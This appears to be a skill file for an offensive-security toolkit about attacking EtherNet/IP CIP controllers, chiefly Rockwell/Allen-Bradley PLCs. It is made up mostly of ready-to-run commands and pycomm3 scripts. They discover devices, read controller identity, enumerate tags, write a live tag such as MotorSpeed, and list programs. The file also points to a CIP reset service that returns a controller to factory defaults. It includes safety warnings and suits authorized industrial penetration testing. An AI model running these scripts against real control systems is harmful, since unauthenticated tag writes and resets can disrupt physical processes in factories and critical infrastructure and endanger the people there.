---
name: ics-ethernetip-cip
description: "EtherNet/IP CIP attack skill — device discovery, identity read, tag enumeration, parameter read/write, PLC program upload/download, Rockwell/AB-specific attacks."
metadata:
  subdomain: ics-ot
  tags: [ethernetip, cip, rockwell, allen-bradley, logix, plc, ics, ot, port-44818]
  mitre_ics_attack: [T0801, T0802, T0855, T0836, T0831, T0843, T0861]
---

# EtherNet/IP CIP Attack

EtherNet/IP (Industrial Protocol) uses the Common Industrial Protocol (CIP) for industrial automation. Dominant in North America, used by Rockwell Automation/Allen-Bradley, Omron, Schneider Electric. Runs on **TCP port 44818** (explicit messaging) and **UDP port 2222** (implicit/IO messaging). Standard CIP has no authentication.

> **Safety Warning:** CIP controls Rockwell/Allen-Bradley PLCs widely used in manufacturing, automotive, food processing, and critical infrastructure. Tag writes and program modifications affect live processes.

## Common Ports
- **44818/tcp** — EtherNet/IP explicit messaging (CIP)
- **2222/udp** — EtherNet/IP implicit/IO messaging
- **44818/udp** — EtherNet/IP encapsulation (ListIdentity)

## Discovery

```bash
# Nmap EtherNet/IP discovery
nmap -p 44818 --open -sV --script=enip-info 10.0.0.0/24

# UDP ListIdentity broadcast
nmap -p 44818 -sU --script=enip-info 10.0.0.0/24

# Metasploit EtherNet/IP scanner
msfconsole -q -x "use auxiliary/scanner/scada/ethernetip_info; set RHOSTS 10.0.0.0/24; run; exit"
```

## Device Identity Read

```python
# pycomm3 — Read Rockwell/AB PLC identity and tags
python3 -I -c '
from pycomm3 import LogixDriver

with LogixDriver("TARGET_IP") as plc:
    # Device identity
    info = plc.get_plc_info()
    print(f"Product Name:  {info.get(\"product_name\")}")
    print(f"Serial Number: {info.get(\"serial_number\")}")
    print(f"Product Type:  {info.get(\"product_type\")}")
    print(f"Revision:      {info.get(\"revision\")}")
    print(f"Vendor:        {info.get(\"vendor\")}")
    print(f"Status:        {info.get(\"status\")}")
    print(f"Keyswitch:     {info.get(\"keyswitch\")}")
    
    # Read program name
    name = plc.get_plc_name()
    print(f"PLC Name:      {name}")
'
```

## Tag Enumeration & Read

```python
# Enumerate all tags (data points)
python3 -I -c '
from pycomm3 import LogixDriver

with LogixDriver("TARGET_IP") as plc:
    tags = plc.get_tag_list()
    print(f"Total tags: {len(tags)}")
    for tag in tags[:50]:  # First 50
        print(f"  {tag.tag_name:40s} Type: {tag.type_name:15s} Dim: {tag.dimensions}")
    
    # Read specific tags
    result = plc.read("MotorSpeed", "TankLevel", "PumpStatus")
    for tag_result in result:
        print(f"  {tag_result.tag}: {tag_result.value} ({tag_result.type})")
'
```

## Tag Write (HIGH RISK — RoE Required)

```python
# Write to PLC tags
python3 -I -c '
from pycomm3 import LogixDriver

with LogixDriver("TARGET_IP") as plc:
    # Read original
    original = plc.read("MotorSpeed")
    print(f"Original MotorSpeed: {original.value}")
    
    # Write new value
    result = plc.write("MotorSpeed", 1500)
    print(f"Write result: {result.value}")
    
    # Verify
    verify = plc.read("MotorSpeed")
    print(f"Verified: {verify.value}")
    
    # RESTORE
    plc.write("MotorSpeed", original.value)
    print(f"Restored to: {original.value}")
'
```

## Program Upload/Download (CRITICAL RISK)

```python
# Upload (read) PLC program — useful for analysis
# Download (write) PLC program — EXTREME RISK

# pycomm3 supports reading program structure
python3 -I -c '
from pycomm3 import LogixDriver

with LogixDriver("TARGET_IP") as plc:
    # Read program list
    programs = plc.get_tag_list(program="*")
    print(f"Programs found: {len(programs)}")
    for p in programs[:20]:
        print(f"  {p.tag_name}")
'
```

## CIP Generic Message Abuse

```python
# Send raw CIP service requests
python3 -I -c '
from pycomm3 import LogixDriver

with LogixDriver("TARGET_IP") as plc:
    # CIP Service: Get Attribute All (0x01)
    # Can enumerate internal controller objects
    
    # CIP Service: Reset (0x05) — DANGEROUS
    # Can reset the controller to factory defaults
    
    # CIP Service: Get/Set Attribute Single
    # Can read/modify individual object attributes
    pass
'
```

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State (tag read)
- **T0802** — Automated Collection (periodic tag polling)
- **T0855** — Unauthorized Command Message (CIP services)
- **T0836** — Modify Parameter (tag write)
- **T0831** — Manipulation of Control
- **T0843** — Program Download (PLC program modification)
- **T0861** — Point & Tag Identification (tag enumeration)
